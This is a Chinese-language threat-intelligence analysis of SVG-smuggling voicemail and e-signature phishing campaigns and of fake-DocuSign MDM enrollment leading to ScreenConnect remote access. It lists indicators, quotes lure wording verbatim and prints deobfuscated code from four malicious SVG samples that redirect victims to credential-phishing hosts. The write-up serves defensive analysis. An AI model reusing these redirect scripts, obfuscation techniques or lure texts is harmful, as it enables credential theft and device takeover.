# [事件] 企业语音留言与 DocuSign 电子签 SVG 走私钓鱼及假 MDM 静默纳管

* **攻击类型**：密码框诱导（SVG 走私邮件钓鱼 / AitM 中间人凭据与会话窃取）及伪造文档签名诱导恶意 MDM 静默纳管
* **活跃时间与地区**：2024 年底至 2026 年 10 月 · 全球多国企业办公邮箱（重点针对制造业与工业领域，占比超 50%，其次为金融服务业；微软 2026 年 2 月单次追踪即向 23 个国家超 53,000 家组织投递约 120 万封 SVG 钓鱼邮件；INKY 于 2026 年 6 月 1 日至 8 月 4 日单波次拦截针对 5,527 家组织的 26,589 封语音留言 SVG 钓鱼信；Hoxhunt 2026 报告显示恶意 SVG 附件在 2025 年同比激增 50 倍）
* **涉事软件与样本**：
  * **伪装品牌与业务主题**：DocuSign、Dropbox Sign、Microsoft SharePoint、Microsoft 365 / Office 365、Microsoft Teams、Microsoft Excel、Adobe PDF、Dropbox、Google Voice、RingCentral、Xerox VersaLink
  * **涉案文件与恶意 MDM/RMM 组件**：伪装语音留言/合同/PDF/发票的 `.svg` 与 `.pdf.svg` 附件（`PLAY_Voice-….svg`、`23mb – PDF- 6 pages.svg`、`voicemail_vrecording.svg`、`invoice_April.svg`、`document_review_2025.svg`、`New Received FAX -REF[number].svg`）、假 DocuSign 安装器 `eD0cuSign_Installer.msi`（实为 Hexnode MDM 安装包，含 Hexnode Gateway、Hexnode agent 及 PostgreSQL 组件）、Rippling MDM 代理（`C:\Windows\System32\config\systemprofile\AppData\Local\mdm\{GUID}.msi`、`C:\Rippling\daemon.exe`）、未经授权部署的 ScreenConnect RMM 客户端、以及内嵌于 SVG Base64 ZIP 中的 `Troj/AutoIt-DHB`（释放 `Nymeria` 键盘记录器）
  * **关联 AitM 钓鱼套件**：`Tycoon2FA`、`Mamba2FA`、`Sneaky2FA`
  * **涉案钓鱼域名与 C2/中继节点**：`kmnl[.]cpfcenters[.]de`、`rhanksharborpartners[.]club`、`tyksh0fd4btyksh0fd4b.csnjoight[.]com`、`test.excellencesinfo[.]com`、`60j.skywardjourney[.]ru`、`AuD8.enterszcainmenthub[.]ru`、`pkns.sidhtech[.]com`、`vchus3.zaisanmobnj[.]es`、`webdocusign.viewportal[.]es`、`teams-microsoftcom5d41402abc4b2a76b9719d911017c592.kiratham[.]com`、`relay.bobdthjau[.]com:8041`、`relay.pronconetydesire[.]online:8041`；本地关联实样外联节点 `yuv[.]soundestlink[.]com`、`azsharepointonlinem[.]faxstoragepro[.]com`、`docsendprocurementauthsentisign.edgarpenscabinets[.]live`、`tomswyers[.]com`
  * **关联本地样本（4 份已归档）**：`d7c17b9e274b724ad1a8c385173b0beba9ba0b3132e7b4aa47d7b8a31698d2bb`（1,442 B）、`fa0f8f2150a17dc98c99f44e25419ed4e68010a5ad8a6418627e8a061854e477`（1,307 B）、`28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313`（215,920 B）、`9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622`（471 B）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：投递伪装通知与 SVG 附件走私（Contact & Smuggling）

* **行为序列与强迫交互**：
  1. **利用网关与终端解析差异（SVG 走私）**：攻击者利用邮件安全网关常将 `.svg` 视为无害静态矢量图放行、而 Windows 等桌面系统双击 `.svg` 默认调用浏览器将其作为可执行 XML/HTML DOM 与 JavaScript 网页渲染的机制错位，向企业邮箱批量投递伪装语音留言、传真回执、待签合同或共享文档的邮件。
  2. **信封层与文本层规避**：
     * **MIME 类型错标与内部发件人仿冒（INKY 2026-06~08 战役）**：95% 的邮件伪造收件人所在企业域名作为内部发件人（未通过邮件服务器认证），并将 `.svg` 附件（部分呈 `.svg….txt` 命名）在邮件头中声明为 `text/plain` 而非 `image/svg+xml`；利用收件人邮箱 `@` 前缀自动拼接个性化主题，发信节奏严格集中在周一至周四工作时段（周三达峰，周末暂停）。在 Microsoft 原生垃圾邮件评分（SCL）中，75%（19,994 / 26,589 封）被判为 `0` 或 `1`（非垃圾邮件直接进收件箱）。
     * **自发自收 + BCC 隐藏真实目标（Microsoft 2025-08 战役）**：利用被盗小型企业邮箱自发自收（发件人与主收件人地址相同），将真实受害者置于 BCC 密送列表，附带仿 PDF 命名附件 `23mb – PDF- 6 pages.svg`（本地实样 `28a48666` 亦使用双扩展名 `Contract_Agreement-2025_3395SLE_e-SignatureRequired898841_395.pdf.svg`）。
     * **隐藏商业图表与散文注释欺骗扫描器**：在 SVG 头部插入设置 `opacity="0"`、透明填充（`fill="transparent"`）的虚假商业绩效柱状图，或在 `<text>` 的 `data-analytics` 属性及注释中嵌入大量商业术语（`revenue`、`operations`、`risk`、`shares`、`quarterly`、`annual`、`kpi`）、维基百科片段或 AI 生成的英文散文，规避静态内容检测。
  3. **假电子签与假会议邀请引流（Huntress 2026-10 MDM 纳管战役）**：
     * **Hexnode 分支**：攻击者发送主题含合作机构名称的招标/审阅邮件，内附伪造 DocuSign 下载链接 `https://webdocusign.viewportal[.]es/Windows/download/index.php`。
     * **Rippling 分支**：一名企业前台接待员收到主题为税务咨询的邮件，内含伪装为 Microsoft Teams 会议邀请的 Google 重定向链接 `https://www.google.com/url?q=https://teams-microsoftcom5d41402abc4b2a76b9719d911017c592.kiratham[.]com/teams/?c4ca4238a0b923820dcc509a6f75849b...`。

* **真实诱骗原话 / 界面文案**：

> **【语音留言与传真类邮件主题 / 正文原话】**
> * `"mCaller left [name] - 34s Preview vHC-[date] [number]"`（“mCaller 给 [姓名] 留言 - 34 秒预览……”；INKY 实测 99.5% 邮件自动抓取邮箱前缀填入 `<name>`，甚至出现 `"mCaller left Accountspayable"` 等机械拼接错误）
> * `"New Voicemail [recipient's email username]"`（“新语音留言 [收件人邮箱用户名]”）
> * `"You have a new voicemail"`（“您有一条新的语音留言”）
> * `"New Voicemail from [email username]"`（“来自 [邮箱用户名] 的新语音留言”）
> * `"Attn: Audio Recording REC#[numbers].wav Transcript [date] January 2025"`（“收件人注意：录音文件 REC#[编号].wav 转录文本 2025 年 1 月 [日期]”）
> * `"New Received FAX -REF#7a1ef15b2bc69cbec902b5964fed2768"`（“新收到传真 - 参考号#7a1ef15b2bc69cbec902b5964fed2768”）
> * `"Your RemittanceReciept Fax-[date]/2025 [time] Contact – [email address]"`（“您的汇款回执传真 - [日期]/2025 [时间] 联系人 - [邮箱地址]”）
>
> **【电子签合同、财务发票与协作审阅类邮件主题】**
> * `"eSignature Required: Capital Funding Docs Via e-Docs Ref-[random characters]"`（“需要电子签名：通过 e-Docs 发送的资本融资文件 参考号-[随机字符]”）
> * `"Please Sign Document"` / `"Please Sign Document below"`（“请签署文档” / “请签署下方文档”）
> * `"Time to Sign: 2025 SuperAnnuation Enrollment Agreement (January 2025)."`（“签署时间到：2025 年退休金加入协议（2025 年 1 月）。”）
> * `"Action: Scan Data: Distribution Agreement for your review and signature."`（“待办操作：扫描数据：供您审阅并签署的分销协议。”）
> * `"URGENT: Title Order Request"`（“紧急：产权订单请求”）
> * `"Benefits Enrollment Plan and Salary Adjustment..."`（“福利加入计划与薪资调整……”）
> * `"ATTN: Official Invitation to Submit Proposal"` / `"Review Required"`（“收件人注意：提交提案的正式邀请” / “需要审阅”，Huntress Hexnode 案件）
> * `"Re: Tax Planning and Preparation Inquiry"`（“回复：税务规划与申报咨询”，Huntress Rippling 案件）

#### 阶段 2：浏览器打开 SVG 画布 / 跳转人机校验与诱导下载

* **行为序列与强迫交互**：
  1. **画布本地渲染与点击诱饵（Click-to-View / Play）**：受害者双击 `.svg` 附件后，默认浏览器打开新标签页渲染内容：
     * **超链接文字 / 远端栅格伪装图**：最简版直接渲染收件人邮箱前缀加提示文字，或加载托管在攻击者域名（如 `LegalSkillsTraining` 站点）及 Google Doc 上高仿 DocuSign、SharePoint 通知界面；点击画布任意区域即触发跳转。
     * **本地高仿电子签卡片（实样 `28a48666`）**：直接绘制蓝白配色的 `Dropbox Sign` 邮件样式矢量界面，显示目标姓名、完整邮箱、PDF 文件名与过期截止日期，引导点击黑色 `VIEW DOCUMENT` 按钮；监听 `pointermove` 后首次 `click`，随机延迟 `400–1000 ms` 跳转外部钓鱼门户并自动拼接邮箱参数。
     * **静默延迟跳转与多跳重定向（实样 `d7c17b9e`、`fa0f8f21`、`9966344d`）**：部分样本通过根元素 `onload`、`requestIdleCallback` / `setTimeout` 或 `<foreignObject>` 内嵌 `<script src>` 无需点击即自动跳转，经 Cloudflare Workers（`https://[8-char hex].[32-char hex].workers.dev/?qrc=[Base64邮箱]`）或动态拼接 URL 将目标邮箱带入下一跳。
  2. **Turnstile / CAPTCHA 人机校验盾牌阻断扫描**：落地页首先弹出 Cloudflare Turnstile 或同类人机验证框，要求受害者勾选复选框以“验证人类身份”，借此阻断自动化安全爬虫并延长驻留信任。
  3. **本地 HTML 走私与 SMB/ZIP 载荷分支（Sophos 2025-02）**：部分 SVG 内链指向“Shared File”下载本地 HTML（呈现模糊 PDF 背景与 `Open` 按钮）并尝试唤起 `trycloudflare.com` 下的网络共享路径；另有部分 SVG 内嵌 Base64 编码的 ZIP 压缩包，内含一个受密码保护的 Windows 可执行程序与一个存放该解压密码的明文 TXT 文件。
  4. **MDM 伪装下载与链接自动注册（Huntress 2026-10）**：
     * **Hexnode 分支**：点击邮件链接后，浏览器从 `webdocusign.viewportal[.]es` 向 Microsoft Edge 临时下载目录拉取伪装电子签安装包的 `eD0cuSign_Installer.msi`。
     * **Rippling 分支**：点击 Teams 假链接后跳转至标题为 `"Calendar"` 的高仿日程页面，随即重定向至 `/teams/14/enroll14.php`，约 1 分钟后在终端写入 Rippling 注册表项并静默下载 `C:\Windows\System32\config\systemprofile\AppData\Local\mdm\{GUID}.msi`。

* **真实诱骗原话 / 界面文案**：

> **【SVG 画布及落地页前置诱导原话】**
> * `"Click To Open"`（“点击打开”，前置收件人邮箱用户名）
> * `"Click the link below to listen to the voicemail."`（“点击下方链接收听语音留言。”）
> * `"Verify you are human"` / `"Security verification"`（Cloudflare CAPTCHA / Turnstile 人机校验提示：“验证您是人类” / “安全验证”）
> * **【实样 `28a48666` 本地实拍界面文案】**：`"Dropbox Sign"` / `"heidi.envis"` / `"A document has been sent to you for review and signature."` / `"VIEW DOCUMENT"` / `"Document Name: [Quintessencegb]Contract_Agreement-e-SignatureRequired2025SLE395.pdf"` / `"Recipient: heidi.envis@quintessencegb.com"` / `"Expiration Date: 22 October 2025"` / `"Alternative Signing Method: Go to www.dropbox.com/sign, click on 'Access Documents,' and enter the security code: 26E8A56C282A48A8B6A661FF1EEE3D602"`（“已向您发送一份待审阅并签署的文档 / 查看文档 / 文档名称 / 收件人 / 过期日期 / 备用签署方式……”）

![阶段 2 实景（本机实拍）：实样 28a48666 浏览器渲染高仿 Dropbox Sign 电子签合同通知卡片（含收件人邮箱、截止日期与 VIEW DOCUMENT 诱导按钮）](../../assets/samples/web/28a486666e96_offline_browser.png)

![阶段 2 实景（本机实拍参考界面）：典型本地安全文档查看器跳板页（Secure Document Viewer 蓝色虚线框与 Click here to view document 按钮）](../../assets/samples/web/a7184bef3952_offline_browser.png)

![阶段 2 实景（本机实拍参考界面）：典型模糊发票/已审批单据诱饵背景（Secured PDF Online Document 与蓝色 View On Adobe 按钮）](../../assets/samples/web/2b2185b4b4e1_offline_browser.png)

#### 阶段 3：端内强迫交互、预填邮箱凭据输入与 MDM 静默纳管

* **行为序列与强迫交互**：
  1. **品牌高仿登录页与预填账号密码框**：通过人机验证（或由 SVG 内嵌 Base64 HTML 直接在浏览器 DOM 本地解码展开）后，页面呈现实体企业邮箱（Microsoft 365 / Office 365、Google Voice、Dropbox、Adobe PDF）登录框；页面往往从真 `login.live.com` 预拉取登录动画，并读取 URL 查询参数或 Fragment（`#email`）自动预填受害者完整企业邮箱及所属公司名称，仅留空密码框诱导输入，以“验证身份才能收听语音/下载或解锁文档”。
  2. **AitM 实时中继认证**：在采用 `Tycoon2FA`、`Mamba2FA`、`Sneaky2FA` 等套件的攻击链路中，钓鱼门户充当中间人反向代理（Adversary-in-the-Middle），将受害者输入的账号、密码与多因素认证（MFA）操作实时转发至真实 Microsoft 365 等服务。
  3. **恶意 MDM 安装与无弹窗 `SYSTEM` 级驻留（Huntress 2026-10）**：
     * **Hexnode 分支**：受害者运行 `eD0cuSign_Installer.msi` 后，设备安装合法的 Hexnode Gateway、Hexnode agent 及 PostgreSQL 组件，正式接入攻击者控制的 Hexnode MDM 租户。
     * **Rippling 分支**：由网页触发的 Rippling 在线管理代理将 `C:\Rippling\daemon.exe` 以 `SYSTEM` 最高权限安装到终端，完成恶意租户纳管。

* **真实诱骗原话 / 界面文案**：

> **【高仿凭据弹窗与登录框参考界面文案（本机实拍参考图）】**
> * `"Protected from unauthorized access: Sign in with correct email credentials to view Document."` / `"Enter Password"` / `"View File"`（“受未授权访问保护：请使用正确的邮箱凭据登录以查看文档 / 输入密码 / 查看文件”）
> * `"Adobe PDF — SIGN IN TO VIEW DOCUMENT"` / `"Password"` / `"View Document"`（“Adobe PDF — 登录以查看文档 / 密码 / 查看文档”）
> * `"Enter password"` / `"This is a secured Document 🔒. Login to Access Document!"` / `"Scanned Document02901.pdf"` / `"Download"`（“输入密码 / 这是一份受保护文档。请登录以访问文档！/ 下载”）

![阶段 3 实景（本机实拍参考界面）：高仿微软 Excel 在线文档锁屏弹窗（已预填受害者邮箱并提示 Sign in with correct email credentials to view Document）](../../assets/samples/web/5102722bb679_offline_browser.png)

![阶段 3 实景（本机实拍参考界面）：模糊发票背景下弹出 Adobe PDF 登录框（SIGN IN TO VIEW DOCUMENT）诱导输入密码](../../assets/samples/web/db7d62a6f2ef_offline_browser.png)

![阶段 3 实景（本机实拍参考界面）：高仿 Microsoft 365 输入密码页（Enter password 与 Login to Access Document! 提示）](../../assets/samples/web/8f04100e8545_offline_browser.png)

#### 阶段 4：会话令牌窃取、键盘记录与持久远控收割

* **行为序列与强迫交互**：
  1. **按键实时捕获与多路外传**：iFrame 内的 `EventListener` 在用户输入过程中实时捕获键盘击键（Sophos 实测），立即回传至钓鱼宿主域，部分变体甚至同步转发至多个外联站点或 Telegram Bot API；AitM 门户同步截获真实登录返回的有效会话令牌（Session Token），绕过 MFA 保护。
  2. **接管邮箱与二次扩张**：Cloudflare 报告指出攻击者利用窃取的凭证与会话令牌创建隐藏邮箱收信规则（Hidden Mail Rules）、向企业内部联系人发起二次钓鱼、窃取敏感数据及发起欺诈性转账（Fraudulent Transactions）并维持长期访问权限。
  3. **键录木马落地**：在 Sophos 分析的 Base64 ZIP 变体中，受害者解压运行伪装程序后触发 `Troj/AutoIt-DHB` 脚本，在本地安装 `Nymeria` 键盘记录器持续窃密。
  4. **MDM 下发远控持久化（Huntress 2026-10）**：
     * **Hexnode 分支**：攻击者随即通过已注册的 Hexnode MDM 向受控终端部署 `ScreenConnect` 并回连 `relay.bobdthjau[.]com:8041`。当企业 MSP 发现告警并卸载 ScreenConnect 后，仅数小时攻击者便再次借助底层 Hexnode MDM 通道重新静默投放并连回同一中继节点，直至 SOC 隔离主机。
     * **Rippling 分支**：安装 `C:\Rippling\daemon.exe` 约 35 分钟后，攻击者利用 Rippling MDM 以 `SYSTEM` 权限直接下发运行 `ScreenConnect` 安装器，回连 `relay.pronconetydesire[.]online:8041`。

* **真实诱骗原话 / 界面文案**：本阶段以后台数据外传、AitM 会话劫持及 MDM 静默下发 RMM 远控为主，原文未披露额外面向用户的诱骗话术。

---

### 真实样本静态逆向与代码对抗特征

#### 1. 报告披露的在野混淆对抗模式
* **LLM 风格业务术语编码（Microsoft 2025-09）**：在不可见 `<text data-analytics="...">` 属性中拼接商业词汇序列并由脚本解码，特征包括：
  * 冗余描述性标识符拼接十六进制后缀：`processBusinessMetricsf43e08`、`parseDataFormatf19e04`、`convertMetricsDataf98e36`、`initializeAnalytics4e2250`、`userIdentifierb8db`、`securityHash9608`；
  * 通用 AI 风格英文注释：`"Advanced business intelligence data processor"`、`"Business terminology parser for standardized format conversion"`、`"Generate secure processing token for data validation"`；
  * 完整 XML 声明搭配 `<![CDATA[...]]>` 包裹脚本及 `opacity="0"` 透明柱状图垫片。
* **生物学术语混淆与动态 DOM 注入（INKY / Kaseya 2026-08）**：使用 `intronGap91`、`riboUnit30`、`vectorArm37`、`codonBuf13Go`、`primerSet56` 等无意义变量名；通过 `String.fromCharCode(104,116,116,112,115)`（`"https"`）与 `String.fromCharCode(46,112,104,112)`（`".php"`）运行期拼装路径；经 `document.createElementNS(...)` 创建脚本节点，配合 `requestIdleCallback` / `setTimeout` 延迟执行并调用 `window.fetch(...)` 拉取二阶段。
* **不可见 Unicode 二进制编码与后端多态（Cloudflare 2025-05）**：外链二阶段脚本利用特定不可见 Unicode 字符映射为 8 位二进制字节流再解码为 ASCII；服务端对连续 5 次请求返回 5 套变量名与回调域名完全不同的混淆脚本（Backend Polymorphism），且在 `document.write` 注入执行后立即删除脚本节点，若命中反调试/分析环境检测则重定向至 `bestbuy[.]com` 或 `target[.]com`。

#### 2. 本地落盘实样字节级逆向实证
* **实样 1：`d7c17b9e...`（1,442 字节，明文 SVG `onload` + 十六进制解码 + 白色贝塞尔路径垫片）**
  * 根元素 `<svg ... onload="redirectToLink()">` 绑定加载事件，同时内置填充色为白色（`style="fill:#fff"`）的真实贝塞尔曲线 `<path>` 以规避“空壳 SVG 无矢量节点”启发式检测；`hexUrl` 解码指向 `hxxps://yuv[.]soundestlink[.]com/ce/c/...`：
```xml
<svg xmlns="http://www.w3.org/2000/svg" version="1.1"
   width="537.40002" height="231.93333" viewBox="0 0 537.40002 231.93333"
   onload="redirectToLink()">
   <script type="text/javascript">
      function hexToString(hex) {
         return hex.match(/.{1,2}/g).map(byte => String.fromCharCode(parseInt(byte, 16))).join('');
      }
      function redirectToLink() {
         var hexUrl = "68747470733a2f2f7975762e736f756e646573746c696e6b2e636f6d2f...";
         var url = hexToString(hexUrl);
         window.location.href = url;
      }
   </script>
   <g transform="matrix(1.3333333,0,0,-1.3333333,0,231.93333)"><g transform="scale(0.1)">
     <path d="m 2015.26,0 c 1112.97,0 2015.25,389.41 2015.25,869.75 ..." style="fill:#fff;fill-opacity:1;fill-rule:nonzero;stroke:none"/>
   </g></g>
</svg>
```
* **实样 2：`fa0f8f21...`（1,307 字节，ECMAScript 仿射解码 + 隐藏全屏锚点 + AI 散文注释）**
  * 首尾嵌入两句英文散文 XML 注释（`<!-- He composed a beautiful painting in the woods. . -->` 与 `<!-- A writer created a beautiful painting in the desert. -->`），声明隐藏锚点 `<a id="xicebi" href="" style="display:none;" target="_blank"></a>`，通过 `yoluqo()`（字符串反转 → 剔除 `xqzmv` → `(parseInt(hex, 16) - 7) / 3` 仿射解密）校验后直接跳转并激活全屏锚点至 `hxxps://azsharepointonlinem[.]faxstoragepro[.]com/MAZRA#jjimenez@perustn[.]com`：
```javascript
function yoluqo(str) {
  let riqufo = str.split("").reverse().join("");
  let wijuro = riqufo.replace(/[xqzmv]/g, "");
  let wakili = wijuro.split("-").map(hex => String.fromCharCode((parseInt(hex, 16) - 7) / 3)).join("");
  return wakili;
}
if (qoruza) { window.location.href ="https://azsharepointonlinem.faxstoragepro.com/MAZRA#jjimenez@perustn.com"; }
const qafena = document.getElementById("xicebi");
if (qafena) { qafena.href ="https://azsharepointonlinem.faxstoragepro.com/MAZRA#jjimenez@perustn.com"; qafena.style.display = "block"; }
```
* **实样 3：`28a48666...`（215,920 字节，高仿 Dropbox Sign 电子签 + 分布式 `data-*` Base64 分片拼接 + 交互门控跳转）**
  * 通过矢量 `<path>` 与文字精准渲染企业目标名称及邮箱，尾部在 `<ellipse>`/`<circle>`/`<rect>`/`<path>` 的 13 个 `data-*` 属性中分散存储 Base64 URL 片段，配合交互门控（须先触发 `pointermove` 再触发 `click`）及 `400–1000 ms` 随机延迟拼装跳转至 `hxxps://docsendprocurementauthsentisign.edgarpenscabinets[.]live/OP32Y/?email=` 并附带 Base64 编码的收件人邮箱：
```javascript
function mdzqCyaPhI(d) { return atob(d); }
// VJTFWF() 依次读取 zvLDqnKdsy..DdpcLeJxfP 等 13 个矢量元素的 data-* 属性拼接到 KkstPZnaQ
DJfThyqAh[sBBEJQGj]("pointermove", function(e) {
    if (moved) return;
    moved = true;
    DJfThyqAh[sBBEJQGj]("click", function(ev) {
        if (udXVFEUAm) return;
        udXVFEUAm = true;
        VJTFWF();
        var out = mdzqCyaPhI(KkstPZnaQ);
        var link = out + "aGVpZGkuZW52aXNAcXVpbnRlc3NlbmNlZ2IuY29t";
        (window[EtiuMe] || window.setTimeout)(function() {
            window[awxpdTmhb][geqZRajg] = link;
        }, Math.floor(Math.random()*600)+400);
    }, {once:true});
}, {once:true});
```
* **实样 4：`9966344d...`（471 字节，极简 `<foreignObject>` 外链脚本加载器）**
  * 全文件无任何可见文字或绘图节点，仅借 `<foreignObject>` 嵌套 XHTML `<body>` 通过 `<script src>` 加载含个体追踪参数的外链：
```xml
<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%">
  <foreignObject class="node" x="0" y="0" width="100%" height="100%">
    <body xmlns="http://www.w3.org/1999/xhtml">
      <!-- 51xdhx42tth9x4skxmd6b89e3 -->
      <meta name="viewport" content="width=device-width, initial-scale=1.0"/>
      <script src="https://tomswyers.com/?u=s4xy7qaxx2hlwzxcrde2rha"></script>
    </body>
  </foreignObject>
</svg>
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Sophos X-Ops: SVG Phishing — How Attackers Abuse Scalable Vector Graphics for Voicemail Lures (2025-02)](https://www.sophos.com/en-us/blog/svg-phishing)
  * [Cloudflare Cloudforce One: SVGs — The Hacker's Canvas for Credential Phishing (2025-05)](https://www.cloudflare.com/cloudforce-one/research/svgs-the-hackers-canvas)
  * [Microsoft Security Blog: AI vs. AI — Detecting an AI-Obfuscated SVG Phishing Campaign (2025-09-24)](https://www.microsoft.com/en-us/security/blog/2025/09/24/ai-vs-ai-detecting-an-ai-obfuscated-phishing-campaign)
  * [Kaseya / INKY: SVG Smuggling Voicemail Phishing Campaign Hits 5,527 Organizations (2026)](https://www.kaseya.com/blog/svg-smuggling-voicemail-phishing-campaign)
  * [Huntress: Attackers Turn Rippling & Hexnode MDM Enrollment via Fake DocuSign into Remote Access (2026-10)](https://www.huntress.com/blog/attackers-turn-mdm-into-remote-access)
* **真实下载样本**：
  * `d7c17b9e274b724ad1a8c385173b0beba9ba0b3132e7b4aa47d7b8a31698d2bb`（[MalwareBazaar](https://bazaar.abuse.ch/sample/d7c17b9e274b724ad1a8c385173b0beba9ba0b3132e7b4aa47d7b8a31698d2bb/) · 样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-Onload-HexRedirect-Phish_d7c17b9e274b_d7c17b9e274b724ad1a8c385173b0beba9ba0b3132e7b4aa47d7b8a31698d2bb.zip`；解包：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-Onload-HexRedirect-Phish_d7c17b9e274b724a.svg`）
  * `fa0f8f2150a17dc98c99f44e25419ed4e68010a5ad8a6418627e8a061854e477`（[MalwareBazaar](https://bazaar.abuse.ch/sample/fa0f8f2150a17dc98c99f44e25419ed4e68010a5ad8a6418627e8a061854e477/) · 样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/Kratos-SVG-SharePoint-Phish_fa0f8f2150a1_fa0f8f2150a17dc98c99f44e25419ed4e68010a5ad8a6418627e8a061854e477.zip`；解包：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/Kratos-SVG-SharePoint-Phish_fa0f8f2150a17dc9.svg`）
  * `28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313`（[MalwareBazaar](https://bazaar.abuse.ch/sample/28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313/) · 样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-ESignPhish_28a486666e96_28a486666e96bc994ba6f417eb84be2d1ee724d1d59e21efb560e4c01a019313.zip`；解包：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-ESignPhish_28a486666e96bc99.svg`）
  * `9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622`（[MalwareBazaar](https://bazaar.abuse.ch/sample/9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622/) · 样本总库：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SVG-MicroRedirectPhish_9966344d07d7_9966344d07d7e6363260d0b8330d67fedc108efc79d462ab9919bbfdbce71622.zip`；解包：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SVG-MicroRedirectPhish_9966344d07d7e636.svg`）
